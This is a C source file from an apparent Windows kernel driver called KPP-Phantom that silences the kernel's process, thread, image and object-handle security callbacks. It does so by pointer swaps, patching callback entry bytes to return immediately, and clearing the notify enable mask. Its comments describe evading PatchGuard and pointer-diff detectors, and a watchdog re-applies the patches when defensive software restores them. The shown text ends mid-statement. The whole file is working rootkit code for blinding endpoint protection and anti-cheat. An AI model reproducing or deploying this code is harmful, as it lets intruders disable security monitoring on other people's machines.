/*
 * KPP-Phantom - hide.c
 *
 * Callback neutralization in three styles:
 *
 *   1. Pool-level pointer swap (--own / --nt)
 *      PatchGuard checksums the static notify routine arrays in ntoskrnl .data
 *      and PsLoadedModuleList. It does not checksum the NonPagedPoolNx blocks
 *      those arrays reference. This path rewrites only pointers inside those
 *      pool blocks:
 *        EX_CALLBACK_ROUTINE_BLOCK (+0x08 Function)
 *            -> KppStubNotify   (returns STATUS_SUCCESS, ignores all args)
 *        OB operation block (+0x28 PreOperation, +0x30 PostOperation)
 *            -> KppStubObPre    (returns OB_PREOP_SUCCESS = 0)
 *            -> KppStubObPost   (VOID)
 *      A baseline-diff detector (GOTCHA) sees that swap: pointers in the
 *      notify arrays no longer match its snapshot or the registered modules.
 *
 *   2. Ghost mode (--ghost, default)
 *      Never touches a callback pointer or any PatchGuard-watched array or
 *      list. Patches the first instruction(s) of each callback entry itself:
 *        VOID callbacks (Ps notify, OB post) -> C3        (ret)
 *        OB pre-operation                    -> 33 C0 C3  (xor eax,eax; ret)
 *      The registered pointer stays bit-identical, so pointer-diff scanners
 *      read a clean table while the callback body never executes. Original
 *      entry bytes (8-byte head) are recorded for restore/unload. Entry
 *      writes go through a writable MDL mapping of the code page; CR0.WP is
 *      never touched (a hypervisor guest can pin it and #GP on the write).
 *
 *   3. Phantom mode (--phantom)
 *      Zero code edits and zero pointer edits: clears the dynamic notify
 *      dispatch bits in PspNotifyEnableMask and completes each OB operation
 *      block's EX_RUNDOWN_REF (+0x38) from idle 0 to completed 1.
 *
 * Ghost and phantom modes start a 100 ms watchdog that re-asserts active
 * neutralization (restored entry bytes, re-enabled mask bits, newly
 * registered callbacks) until restore/unload stops it.
 *
 * Invariants:
 *   - never write a NULL pointer (dispatcher calls without a NULL check)
 *   - pointer swaps stay inside a pool block; ghost writes stay in kernel
 *     executable image code (never ntoskrnl data sections)
 *   - original is read first, stored, and read-back verified
 *   - every patch is reversible; DriverUnload restores unconditionally
 */
#include <ntddk.h>
#include "kpp_ioctl.h"
#include "callbacks.h"
#include "resolve.h"
#include "hide.h"

C_ASSERT(sizeof(KPP_PATCH_RECORD) == 40);
C_ASSERT(sizeof(KPP_PATCH_RESPONSE) == 8 + (KPP_PATCH_MAX * 40));
C_ASSERT(sizeof(KPP_HIDE_RESPONSE) == 20);
C_ASSERT(sizeof(KPP_RESTORE_ONE_REQUEST) == 8);
C_ASSERT(sizeof(KPP_HIDE_REQUEST) == 8);
C_ASSERT(sizeof(KPP_CALLBACK_TARGET) == 40);
C_ASSERT(sizeof(KPP_RUNTIME_RESPONSE) == 24);

/* Set by KppHideInitialize: real ntoskrnl `xor eax,eax; ret` function, or 0. */
static ULONG_PTR g_NtStub = 0;

/* Phantom mode: notify dispatcher bits (image, legacy process, Ex process,
 * legacy thread, Ex thread). PspNotifyEnableMask is a dynamic runtime
 * bitfield updated by every notify registration and removal routine, so it
 * is not a static KPP checksum. */
#define KPP_NOTIFY_MASK_BITS 0x1Fu

/* Self-heal watchdog: started by ghost / phantom hide. Every tick it
 * re-asserts active neutralization so a callback blocker / AC that restores
 * entry bytes, re-sets notify mask bits, or registers fresh callbacks is
 * neutralized again within KPP_WATCH_INTERVAL_MS. */
#define KPP_WATCH_INTERVAL_MS 100u

static KEVENT        g_WatchStop;
static KEVENT        g_WatchStart;
static KMUTEX        g_WatchMutex;
static PETHREAD      g_WatchThread = NULL;
static volatile LONG g_WatchStopFlag = 0;
static volatile LONG g_WatchRuns = 0;
static KPP_CALLBACK_TARGET g_WatchTargets[KPP_TARGET_MAX];

static VOID KppWatchThread(PVOID Context);
static NTSTATUS KppWatchStart(VOID);
static VOID KppWatchStop(VOID);

/* ------------------------------------------------------------------------- */
/* Replacement stubs                                                         */
/* ------------------------------------------------------------------------- */

/*
 * Ps notify callback slot. All variants (legacy, Ex, Ex2) reach here through
 * the same EX_CALLBACK_ROUTINE_BLOCK->Function pointer. Returning
 * STATUS_SUCCESS is a no-op for the VOID variants and "do not veto" for the
 * Ex variants. No argument is dereferenced.
 */
__declspec(noinline)
static NTSTATUS
KppStubNotify(PVOID A, PVOID B, PVOID C)
{
    UNREFERENCED_PARAMETER(A);
    UNREFERENCED_PARAMETER(B);
    UNREFERENCED_PARAMETER(C);
    return STATUS_SUCCESS;
}

/* OB_PREOP_CALLBACK_STATUS: OB_PREOP_SUCCESS == 0. */
__declspec(noinline)
static ULONG
KppStubObPre(PVOID Context, PVOID Info)
{
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Info);
    return 0u;
}

__declspec(noinline)
static VOID
KppStubObPost(PVOID Context, PVOID Info)
{
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Info);
}

static ULONG64
KppReplacementFor(ULONG Kind, ULONG Mode)
{
    /* NT mode: every slot points at the same real ntoskrnl function whose
     * body is `xor eax,eax; ret` — returns STATUS_SUCCESS / OB_PREOP_SUCCESS
     * and ignores every argument. */
    if (Mode == KPP_HIDE_MODE_NT) {
        return (ULONG64)g_NtStub;
    }

    switch (Kind) {
    case KPP_PATCH_KIND_NOTIFY:  return (ULONG64)(ULONG_PTR)&KppStubNotify;
    case KPP_PATCH_KIND_OB_PRE:  return (ULONG64)(ULONG_PTR)&KppStubObPre;
    case KPP_PATCH_KIND_OB_POST: return (ULONG64)(ULONG_PTR)&KppStubObPost;
    default:                     return 0;
    }
}

/* ------------------------------------------------------------------------- */
/* Patch store                                                               */
/* ------------------------------------------------------------------------- */

typedef struct _KPP_PATCH_SLOT {
    volatile ULONG64 *Field;
    ULONG64           Original;
    ULONG64           Replacement;
    ULONG             Kind;
    ULONG             Table;
    ULONG             Slot;
    BOOLEAN           Active;
} KPP_PATCH_SLOT;

static KPP_PATCH_SLOT        g_Patches[KPP_PATCH_MAX];
static ULONG                 g_PatchCount = 0;
static FAST_MUTEX            g_PatchLock;
static BOOLEAN               g_HideReady = FALSE;
static KPP_CALLBACK_TARGET   g_Targets[KPP_TARGET_MAX];

/* ------------------------------------------------------------------------- */
/* Primitive: aligned 8-byte pointer swap inside a verified pool block       */
/* ------------------------------------------------------------------------- */

/*
 * Patchable fields must be aligned 8-byte slots in kernel pool memory.
 * Anything inside the ntoskrnl image (static notify arrays, .data, .text) is
 * refused outright: those are the regions PatchGuard checksums.
 */
static BOOLEAN
KppValidateFieldAddress(volatile ULONG64 *Field)
{
    ULONG_PTR address = (ULONG_PTR)Field;

    if (Field == NULL || (address & 7u) != 0) {
        return FALSE;
    }
    if (!KppIsKernelAddress(address) || KppNtContains(address)) {
        return FALSE;
    }
    if (!MmIsAddressValid((PVOID)address) || !MmIsAddressValid((PVOID)(address + 7))) {
        return FALSE;
    }
    return TRUE;
}

static BOOLEAN
KppReadPointerField(volatile ULONG64 *Field, PULONG64 ValueOut)
{
    if (ValueOut == NULL || !KppValidateFieldAddress(Field)) {
        return FALSE;
    }
    __try {
        *ValueOut = *Field;
        return TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

static BOOLEAN
KppWritePointerField(volatile ULONG64 *Field, ULONG64 Value)
{
    if (!KppValidateFieldAddress(Field)) {
        return FALSE;
    }
    /* x64: an aligned 8-byte store is atomic; no tearing of the pointer. */
    __try {
        *Field = Value;
        return TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

/* ------------------------------------------------------------------------- */
/* Apply / skip / restore one target                                          */
/* ------------------------------------------------------------------------- */

static VOID
KppCountActive(PULONG TotalActive)
{
    ULONG i;
    ULONG active = 0;

    for (i = 0; i < g_PatchCount; i++) {
        if (g_Patches[i].Active) {
            active++;
        }
    }
    *TotalActive = active;
}

static ULONG
KppFindSlotByField(volatile ULONG64 *Field)
{
    ULONG i;

    for (i = 0; i < g_PatchCount; i++) {
        if (g_Patches[i].Field == Field) {
            return i;
        }
    }
    return KPP_PATCH_MAX;
}

/*
 * Applies one pointer swap. Caller holds g_PatchLock.
 * Never fails silently: each outcome increments exactly one counter.
 */
static NTSTATUS
KppApplyOne(ULONG Kind, ULONG Table, ULONG Slot, volatile ULONG64 *Field,
            ULONG64 Replacement, KPP_HIDE_RESPONSE *Totals)
{
    ULONG64 current = 0;
    ULONG64 verify = 0;
    ULONG existing;

    if (Replacement == 0 || Field == NULL) {
        Totals->Failed++;
        return STATUS_INVALID_PARAMETER;
    }
    if (!KppReadPointerField(Field, &current)) {
        Totals->Failed++;
        return STATUS_ACCESS_VIOLATION;
    }

    existing = KppFindSlotByField(Field);
    if (existing < KPP_PATCH_MAX && g_Patches[existing].Active) {
        /* Same replacement: idempotent. Different: mode switch, re-point. */
        if (g_Patches[existing].Replacement == Replacement) {
            Totals->Skipped++;
            return STATUS_SUCCESS;
        }
        if (!KppWritePointerField(Field, Replacement)) {
            Totals->Failed++;
            return STATUS_IO_DEVICE_ERROR;
        }
        if (!KppReadPointerField(Field, &verify) || verify != Replacement) {
            (VOID)KppWritePointerField(Field, g_Patches[existing].Replacement);
            Totals->Failed++;
            return STATUS_IO_DEVICE_ERROR;
        }
        g_Patches[existing].Replacement = Replacement;
        Totals->Patched++;
        return STATUS_SUCCESS;
    }

    /* Already ours from an earlier run of the same mode. */
    if (current == Replacement) {
        Totals->Skipped++;
        return STATUS_SUCCESS;
    }

    /* The field must currently hold a plausible kernel code pointer. */
    if (!KppIsKernelAddress((ULONG_PTR)current) || !KppIsPlausibleCodeAddress((ULONG_PTR)current)) {
        Totals->Failed++;
        return STATUS_INVALID_ADDRESS;
    }

    if (existing == KPP_PATCH_MAX && g_PatchCount >= KPP_PATCH_MAX) {
        Totals->Failed++;
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    /* Narrow the race with a concurrent unregister: re-read right before the
     * store; if the block changed or was recycled, leave it alone. */
    {
        ULONG64 confirm = 0;
        if (!KppReadPointerField(Field, &confirm) || confirm != current) {
            Totals->Skipped++;
            return STATUS_RETRY;
        }
    }

    if (!KppWritePointerField(Field, Replacement)) {
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }

    /* Read-back verification; on mismatch put the original back. */
    if (!KppReadPointerField(Field, &verify) || verify != Replacement) {
        (VOID)KppWritePointerField(Field, current);
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }

    if (existing == KPP_PATCH_MAX) {
        existing = g_PatchCount++;
    }
    g_Patches[existing].Field = Field;
    g_Patches[existing].Original = current;
    g_Patches[existing].Replacement = Replacement;
    g_Patches[existing].Kind = Kind;
    g_Patches[existing].Table = Table;
    g_Patches[existing].Slot = Slot;
    g_Patches[existing].Active = TRUE;

    Totals->Patched++;
    return STATUS_SUCCESS;
}

/* ------------------------------------------------------------------------- */
/* Ghost mode: disarm callback code, leave every callback pointer intact      */
/* ------------------------------------------------------------------------- */

#define KPP_ENTRY_HEAD_BYTES 8u
#define KPP_GHOST_ZERO_BYTES 0xC3C033ULL   /* LE bytes 33 C0 C3: xor eax,eax; ret */

static BOOLEAN
KppPatchIsEntry(ULONG Kind)
{
    return Kind == KPP_PATCH_KIND_ENTRY_VOID || Kind == KPP_PATCH_KIND_ENTRY_ZERO;
}

static BOOLEAN
KppGhostKindFor(ULONG TargetKind, PULONG EntryKind)
{
    if (EntryKind == NULL) {
        return FALSE;
    }
    switch (TargetKind) {
    case KPP_PATCH_KIND_NOTIFY:
    case KPP_PATCH_KIND_OB_POST:
        *EntryKind = KPP_PATCH_KIND_ENTRY_VOID;
        return TRUE;
    case KPP_PATCH_KIND_OB_PRE:
        *EntryKind = KPP_PATCH_KIND_ENTRY_ZERO;
        return TRUE;
    default:
        return FALSE;
    }
}

static ULONG
KppGhostPatchLen(ULONG EntryKind)
{
    return (EntryKind == KPP_PATCH_KIND_ENTRY_ZERO) ? 3u : 1u;
}

/* Patched 8-byte head: VOID -> C3, OB pre-op -> 33 C0 C3, rest unchanged. */
static ULONG64
KppGhostImage(ULONG64 Head, ULONG EntryKind)
{
    if (EntryKind == KPP_PATCH_KIND_ENTRY_ZERO) {
        return (Head & ~0xFFFFFFULL) | KPP_GHOST_ZERO_BYTES;
    }
    return (Head & ~0xFFULL) | 0xC3ULL;
}

static BOOLEAN
KppCodeHead(ULONG_PTR Address, PULONG64 HeadOut)
{
    UCHAR bytes[KPP_ENTRY_HEAD_BYTES];

    if (HeadOut == NULL || !KppSafeReadBytes(Address, bytes, sizeof(bytes))) {
        return FALSE;
    }
    RtlCopyMemory(HeadOut, bytes, sizeof(bytes));
    return TRUE;
}

/* Locks the single page containing the entry for write, falling back to a
 * read lock if the image PTE refuses write access (the alias mapping is
 * writable either way). Returns NULL on failure; the MDL is freed there. */
static PMDL
KppLockCodePage(ULONG_PTR PageBase, ULONG MapLength)
{
    PMDL mdl;

    mdl = IoAllocateMdl((PVOID)PageBase, MapLength, FALSE, FALSE, NULL);
    if (mdl == NULL) {
        return NULL;
    }
    __try {
        MmProbeAndLockPages(mdl, KernelMode, IoWriteAccess);
        return mdl;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        IoFreeMdl(mdl);
    }

    mdl = IoAllocateMdl((PVOID)PageBase, MapLength, FALSE, FALSE, NULL);
    if (mdl == NULL) {
        return NULL;
    }
    __try {
        MmProbeAndLockPages(mdl, KernelMode, IoReadAccess);
        return mdl;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        IoFreeMdl(mdl);
        return NULL;
    }
}

/*
 * Store PatchLen bytes at an executable kernel address through a writable MDL
 * mapping of the containing page. CR0.WP is never touched: on a machine whose
 * hypervisor pins CR0.WP, `mov cr0` with WP cleared raises #GP and bugchecks
 * 0x3B/0xC0000096 from inside the driver. Caller holds g_PatchLock at
 * PASSIVE_LEVEL. 1-byte and aligned 4-byte forms are single stores (the 3-byte
 * zero image preserves the pre-write byte 3 in the same aligned dword), so no
 * other CPU can observe a torn instruction.
 */
static BOOLEAN
KppCodeCommit(ULONG_PTR Address, ULONG64 PreHead, ULONG64 PostHead, ULONG PatchLen)
{
    UCHAR bytes[4];
    ULONG i;
    ULONG_PTR pageBase;
    ULONG pageOffset;
    PMDL mdl;
    PVOID mapped;
    PUCHAR target;
    BOOLEAN wrote = FALSE;

    if (Address == 0 || PatchLen == 0 || PatchLen > sizeof(bytes)) {
        return FALSE;
    }
    if (!KppIsKernelAddress(Address) || !KppIsPlausibleCodeAddress(Address)) {
        return FALSE;
    }

    pageBase = Address & ~(ULONG_PTR)(PAGE_SIZE - 1);
    pageOffset = (ULONG)(Address - pageBase);
    if (pageOffset + PatchLen > PAGE_SIZE) {
        return FALSE;
    }

    for (i = 0; i < PatchLen; i++) {
        bytes[i] = (UCHAR)((PostHead >> (8u * i)) & 0xFFULL);
    }

    mdl = KppLockCodePage(pageBase, pageOffset + PatchLen);
    if (mdl == NULL) {
        return FALSE;
    }
    mapped = MmMapLockedPagesSpecifyCache(mdl, KernelMode, MmNonCached, NULL, FALSE,
                                          NormalPagePriority | MdlMappingNoExecute);
    if (mapped == NULL) {
        MmUnlockPages(mdl);
        IoFreeMdl(mdl);
        return FALSE;
    }

    target = (PUCHAR)mapped + pageOffset;
    __try {
        if (PatchLen == 1) {
            *target = bytes[0];
        } else if (PatchLen == 3 && (((ULONG_PTR)target & 3u) == 0)) {
            ULONG dword = (ULONG)(PreHead & 0xFF000000ULL);
            dword |= (ULONG)bytes[0] | ((ULONG)bytes[1] << 8) | ((ULONG)bytes[2] << 16);
            *(volatile ULONG *)target = dword;
        } else {
            for (i = 0; i < PatchLen; i++) {
                target[i] = bytes[i];
            }
        }
        wrote = TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        wrote = FALSE;
    }

    MmUnmapLockedPages(mapped, mdl);
    MmUnlockPages(mdl);
    IoFreeMdl(mdl);
    return wrote;
}

/*
 * When a slot still carries one of our pointer swaps, the real callback entry
 * is the recorded original, not whatever stub the block field now holds.
 */
static ULONG64
KppEffectiveFunction(ULONG_PTR FunctionField, ULONG64 Current)
{
    ULONG i;

    for (i = 0; i < g_PatchCount; i++) {
        if (g_Patches[i].Field == (volatile ULONG64 *)FunctionField &&
            g_Patches[i].Active &&
            !KppPatchIsEntry(g_Patches[i].Kind)) {
            return g_Patches[i].Original;
        }
    }
    return Current;
}

/*
 * Patches one callback entry. Caller holds g_PatchLock. Every outcome
 * increments exactly one counter (Patched / Skipped / Failed).
 */
static NTSTATUS
KppGhostApplyOne(ULONG TargetKind, ULONG Table, ULONG Slot, ULONG_PTR Function,
                 KPP_HIDE_RESPONSE *Totals)
{
    ULONG entryKind = 0;
    ULONG patchLen;
    ULONG64 head = 0;
    ULONG64 image;
    ULONG existing;

    if (Totals == NULL || Function == 0) {
        return STATUS_INVALID_PARAMETER;
    }
    if (!KppGhostKindFor(TargetKind, &entryKind)) {
        Totals->Failed++;
        return STATUS_INVALID_PARAMETER;
    }
    if (!KppIsKernelAddress(Function) || !KppIsPlausibleCodeAddress(Function)) {
        Totals->Failed++;
        return STATUS_INVALID_ADDRESS;
    }
    if (!KppCodeHead(Function, &head)) {
        Totals->Failed++;
        return STATUS_ACCESS_VIOLATION;
    }
    patchLen = KppGhostPatchLen(entryKind);
    image = KppGhostImage(head, entryKind);
    existing = KppFindSlotByField((volatile ULONG64 *)Function);

    if (existing < KPP_PATCH_MAX) {
        KPP_PATCH_SLOT *old = &g_Patches[existing];

        if (old->Active) {
            if (old->Replacement == image) {
                Totals->Skipped++;
                return STATUS_SUCCESS;
            }
            if (old->Kind == KPP_PATCH_KIND_ENTRY_ZERO && entryKind == KPP_PATCH_KIND_ENTRY_VOID) {
                /* A zero-return entry already neutralizes a VOID callback. */
                Totals->Skipped++;
                return STATUS_SUCCESS;
            }
            if (old->Kind == KPP_PATCH_KIND_ENTRY_VOID && entryKind == KPP_PATCH_KIND_ENTRY_ZERO) {
                /* Same entry registered as void and pre-op: upgrade to the
                 * stronger zero-return image so the pre-op returns 0. */
                ULONG64 upgraded = KppGhostImage(head, entryKind);
                ULONG64 verify = 0;
                if (!KppCodeCommit(Function, head, upgraded, patchLen) ||
                    !KppCodeHead(Function, &verify) || verify != upgraded) {
                    (VOID)KppCodeCommit(Function, upgraded, head, patchLen);
                    Totals->Failed++;
                    return STATUS_IO_DEVICE_ERROR;
                }
                old->Replacement = upgraded;
                old->Kind = entryKind;
                Totals->Patched++;
                return STATUS_SUCCESS;
            }
            /* Same kind, but the entry no longer holds our disarm image: a
             * callback blocker restored the bytes or hooked the entry. Re-arm
             * it in place. The record keeps the original head so an explicit
             * restore still returns the pre-hide bytes. */
            {
                ULONG64 verify = 0;
                if (!KppCodeCommit(Function, head, image, patchLen) ||
                    !KppCodeHead(Function, &verify) || verify != image) {
                    (VOID)KppCodeCommit(Function, image, head, patchLen);
                    Totals->Failed++;
                    return STATUS_IO_DEVICE_ERROR;
                }
                old->Replacement = image;
                Totals->Patched++;
                return STATUS_SUCCESS;
            }
        }
    }

    /* Entry is already a natural no-op: nothing to write, nothing to record. */
    if (entryKind == KPP_PATCH_KIND_ENTRY_ZERO) {
        if ((head & 0xFFFFFFULL) == KPP_GHOST_ZERO_BYTES) {
            Totals->Skipped++;
            return STATUS_SUCCESS;
        }
    } else if ((head & 0xFFULL) == 0xC3ULL) {
        Totals->Skipped++;
        return STATUS_SUCCESS;
    }

    if (existing == KPP_PATCH_MAX && g_PatchCount >= KPP_PATCH_MAX) {
        Totals->Failed++;
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    if (!KppCodeCommit(Function, head, image, patchLen)) {
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }
    {
        ULONG64 verify = 0;
        if (!KppCodeHead(Function, &verify) || verify != image) {
            (VOID)KppCodeCommit(Function, image, head, patchLen);
            Totals->Failed++;
            return STATUS_IO_DEVICE_ERROR;
        }
    }

    if (existing == KPP_PATCH_MAX) {
        existing = g_PatchCount++;
    }
    g_Patches[existing].Field = (volatile ULONG64 *)Function;
    g_Patches[existing].Original = head;
    g_Patches[existing].Replacement = image;
    g_Patches[existing].Kind = entryKind;
    g_Patches[existing].Table = Table;
    g_Patches[existing].Slot = Slot;
    g_Patches[existing].Active = TRUE;
    Totals->Patched++;
    return STATUS_SUCCESS;
}

/* ------------------------------------------------------------------------- */
/* Phantom mode: zero code edits, zero pointer edits                          */
/*                                                                            */
/*   1. PspNotifyEnableMask is a dynamic ULONG bitfield: the registration     */
/*      workers set a bit with `lock bts [mask], imm8` and removal clears it. */
/*      Clearing bits 0..4 makes every notify dispatcher skip its array walk */
/*      without touching the KPP-watched notify arrays or any callback code.  */
/*   2. Each OB operation block carries an EX_RUNDOWN_REF at +0x38. The       */
/*      dispatcher calls ExAcquireRundownProtection first; a completed        */
/*      rundown (value 1) makes it skip Pre/Post with pointers, code and     */
/*      flags untouched. We complete it with a compare-exchange ONLY from    */
/*      the idle value 0, so no in-flight reference can be corrupted.        */
/* ------------------------------------------------------------------------- */

static BOOLEAN
KppMaskBitsClear(volatile LONG *Mask)
{
    return (InterlockedCompareExchange(Mask, 0, 0) & (LONG)KPP_NOTIFY_MASK_BITS) == 0;
}

/* Caller holds g_PatchLock. */
static NTSTATUS
KppPhantomApplyNotifyMask(KPP_HIDE_RESPONSE *Totals)
{
    ULONG_PTR maskAddress = KppGetNotifyMask();
    volatile LONG *mask;
    LONG current;
    ULONG existing;

    if (Totals == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    if (maskAddress == 0 || (maskAddress & 3u) != 0 ||
        !KppIsKernelAddress(maskAddress) || !KppNtDataContains(maskAddress)) {
        Totals->Failed++;
        return STATUS_NOT_FOUND;
    }
    mask = (volatile LONG *)maskAddress;
    existing = KppFindSlotByField((volatile ULONG64 *)maskAddress);

    if (existing < KPP_PATCH_MAX && g_Patches[existing].Active) {
        if (KppMaskBitsClear(mask)) {
            Totals->Skipped++;
            return STATUS_SUCCESS;
        }
        InterlockedAnd(mask, ~(LONG)KPP_NOTIFY_MASK_BITS);
        if (KppMaskBitsClear(mask)) {
            Totals->Patched++;
            return STATUS_SUCCESS;
        }
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }

    if (existing == KPP_PATCH_MAX && g_PatchCount >= KPP_PATCH_MAX) {
        Totals->Failed++;
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    current = InterlockedCompareExchange(mask, 0, 0);
    InterlockedAnd(mask, ~(LONG)KPP_NOTIFY_MASK_BITS);
    if (!KppMaskBitsClear(mask)) {
        Totals->Failed++;
        return STATUS_IO_DEVICE_ERROR;
    }

    if (existing == KPP_PATCH_MAX) {
        existing = g_PatchCount++;
    }
    g_Patches[existing].Field = (volatile ULONG64 *)maskAddress;
    g_Patches[existing].Original = (ULONG64)(current & (LONG)KPP_NOTIFY_MASK_BITS);
    g_Patches[existing].Replacement = 0;
    g_Patches[existing].Kind = KPP_PATCH_KIND_MASK_NOTIFY;
    g_Patches[existing].Table = KPP_PATCH_TABLE_NOTIFY_MASK;
    g_Patches[existing].Slot = 0;
    g_Patches[existing].Active = TRUE;
    Totals->Patched++;
    return STATUS_SUCCESS;
}

/* Caller holds g_PatchLock. Completes one live OB op block's rundown ref. */
static NTSTATUS
KppPhantomCompleteRundown(ULONG_PTR Block, ULONG Slot, KPP_HIDE_RESPONSE *Totals)
{
    ULONG_PTR fieldAddress;
    volatile LONG64 *field;
    LONG64 current;
    ULONG existing;

    if (Totals == NULL || Block == 0) {
        return STATUS_INVALID_PARAMETER;
    }
    fieldAddress = Block + KPP_OB_ENTRY_RUNDOWN_OFFSET;
    field = (volatile LONG64 *)fieldAddress;
    if (!KppValidateFieldAddress((volatile ULONG64 *)fieldAddress)) {
        Totals->Failed++;
        return STATUS_INVALID_ADDRESS;
    }
    existing = KppFindSlotByField((volatile ULONG64 *)fieldAddress);
    current = InterlockedCompareExchange64(field, 0, 0);

    if (existing < KPP_PATCH_MAX && g_Patches[existing].Active) {
        if (current == 1) {
            Totals->Skipped++;
            return STATUS_SUCCESS;
        }
        if (current == 0 && InterlockedCompareExchange64(field, 1, 0) == 0) {
            Totals->Patched++;
            return STATUS_SUCCESS;
        }
        /* A reference is in flight; the watchdog retries next tick. */
        Totals->Skipped++;
        return STATUS_RETRY;
    }

    if (current == 1) {
        /* Already completed by someone else; nothing to record or undo. */
        Totals->Skipped++;
        return STATUS_SUCCESS;
    }
    if (current != 0) {
        Totals->Skipped++;
        return STATUS_RETRY;
    }
    if (existing == KPP_PATCH_MAX && g_PatchCount >= KPP_PATCH_MAX) {
        Totals->Failed++;
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    if (InterlockedCompareExchange64(field, 1, 0) != 0) {
        Totals->Skipped++;
        return STATUS_RETRY;
    }

    if (existing == KPP_PATCH_MAX) {
        existing = g_PatchCount++;
    }
    g_Patches[existing].Field = (volatile ULONG64 *)fieldAddress;
    g_Patches[existing].Original = 0;
    g_Patches[existing].Replacement = 1;
    g_Patches[existing].Kind = KPP_PATCH_KIND_OB_RUNDOWN;
    g_Patches[existing].Table = KPP_PATCH_TABLE_OB;
    g_Patches[existing].Slot = Slot;
    g_Patches[existing].Active = TRUE;
    Totals->Patched++;
    return STATUS_SUCCESS;
}

/* Caller holds g_PatchLock. Uses g_Targets; never called from the watchdog
 * tick (which owns g_WatchTargets under the same lock). */
static BOOLEAN
KppObBlockIsLive(ULONG_PTR Block)
{
    ULONG count;
    ULONG i;

    count = KppCollectObTargets(g_Targets, KPP_TARGET_MAX);
    for (i = 0; i < count; i++) {
        if (g_Targets[i].Block == Block) {
            return TRUE;
        }
    }
    return FALSE;
}

/* Validates an optional HIDE request and resolves the effective mode. */
static NTSTATUS
KppResolveHideMode(const KPP_HIDE_REQUEST *Request, PULONG ModeOut)
{
    ULONG mode = KPP_HIDE_MODE_GHOST;

    if (ModeOut == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    if (Request != NULL) {
        mode = Request->Mode;
    }
    if (mode != KPP_HIDE_MODE_OWN && mode != KPP_HIDE_MODE_NT &&
        mode != KPP_HIDE_MODE_GHOST && mode != KPP_HIDE_MODE_PHANTOM) {
        return STATUS_INVALID_PARAMETER;
    }
    if (mode == KPP_HIDE_MODE_NT && g_NtStub == 0) {
        return STATUS_NOT_FOUND;
    }
    *ModeOut = mode;
    return STATUS_SUCCESS;
}

/* ------------------------------------------------------------------------- */
/* Public operations                                                         */
/* ------------------------------------------------------------------------- */

NTSTATUS
KppHideInitialize(VOID)
{
    KppStubNotify(NULL, NULL, NULL);
    KppStubObPre(NULL, NULL);
    KppStubObPost(NULL, NULL);

    if (KppReplacementFor(KPP_PATCH_KIND_NOTIFY, KPP_HIDE_MODE_OWN) == 0 ||
        KppReplacementFor(KPP_PATCH_KIND_OB_PRE, KPP_HIDE_MODE_OWN) == 0 ||
        KppReplacementFor(KPP_PATCH_KIND_OB_POST, KPP_HIDE_MODE_OWN) == 0) {
        return STATUS_NOT_FOUND;
    }

    /* Locate a real ntoskrnl function whose body is `xor eax,eax; ret`.
     * Optional: HIDE in NT mode returns STATUS_NOT_FOUND without it. */
    g_NtStub = 0;
    if (KppFindNtZeroRetStub(&g_NtStub)) {
        DbgPrint("CtxSvc: nt zero-ret stub %p\n", (PVOID)g_NtStub);
    } else {
        DbgPrint("CtxSvc: no nt zero-ret stub found; NT mode unavailable\n");
    }

    RtlZeroMemory(g_Patches, sizeof(g_Patches));
    ExInitializeFastMutex(&g_PatchLock);
    KeInitializeMutex(&g_WatchMutex, 0);
    KeInitializeEvent(&g_WatchStop, NotificationEvent, FALSE);
    KeInitializeEvent(&g_WatchStart, NotificationEvent, FALSE);
    InterlockedExchange(&g_WatchStopFlag, 0);
    InterlockedExchange(&g_WatchRuns, 0);
    g_WatchThread = NULL;
    g_PatchCount = 0;
    g_HideReady = TRUE;

    DbgPrint("CtxSvc: hide engine ready (notify stub=%p obpre=%p obpost=%p)\n",
             &KppStubNotify, &KppStubObPre, &KppStubObPost);
    return STATUS_SUCCESS;
}

NTSTATUS
KppHideNotify(const KPP_HIDE_REQUEST *Request, KPP_HIDE_RESPONSE *Response)
{
    ULONG count;
    ULONG i;
    ULONG mode = KPP_HIDE_MODE_GHOST;
    NTSTATUS status;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }
    status = KppResolveHideMode(Request, &mode);
    if (!NT_SUCCESS(status)) {
        return status;
    }

    ExAcquireFastMutex(&g_PatchLock);

    if (mode == KPP_HIDE_MODE_PHANTOM) {
        (VOID)KppPhantomApplyNotifyMask(Response);
    } else {
        count = KppCollectNotifyTargets(g_Targets, KPP_TARGET_MAX);
        if (count == 0) {
            DbgPrint("CtxSvc: hide notify - no targets collected\n");
        }

        for (i = 0; i < count; i++) {
            if (mode == KPP_HIDE_MODE_GHOST) {
                ULONG64 current = 0;
                ULONG64 function;

                if (!KppSafeReadU64(g_Targets[i].FunctionField, &current) || current == 0) {
                    Response->Failed++;
                    continue;
                }
                function = KppEffectiveFunction(g_Targets[i].FunctionField, current);
                (VOID)KppGhostApplyOne(g_Targets[i].Kind,
                                       g_Targets[i].Table,
                                       g_Targets[i].Slot,
                                       (ULONG_PTR)function,
                                       Response);
            } else {
                volatile ULONG64 *field = (volatile ULONG64 *)g_Targets[i].FunctionField;
                (VOID)KppApplyOne(KPP_PATCH_KIND_NOTIFY,
                                  g_Targets[i].Table,
                                  g_Targets[i].Slot,
                                  field,
                                  KppReplacementFor(KPP_PATCH_KIND_NOTIFY, mode),
                                  Response);
            }
        }
    }

    Response->Mode = mode;
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);

    if ((mode == KPP_HIDE_MODE_GHOST || mode == KPP_HIDE_MODE_PHANTOM) &&
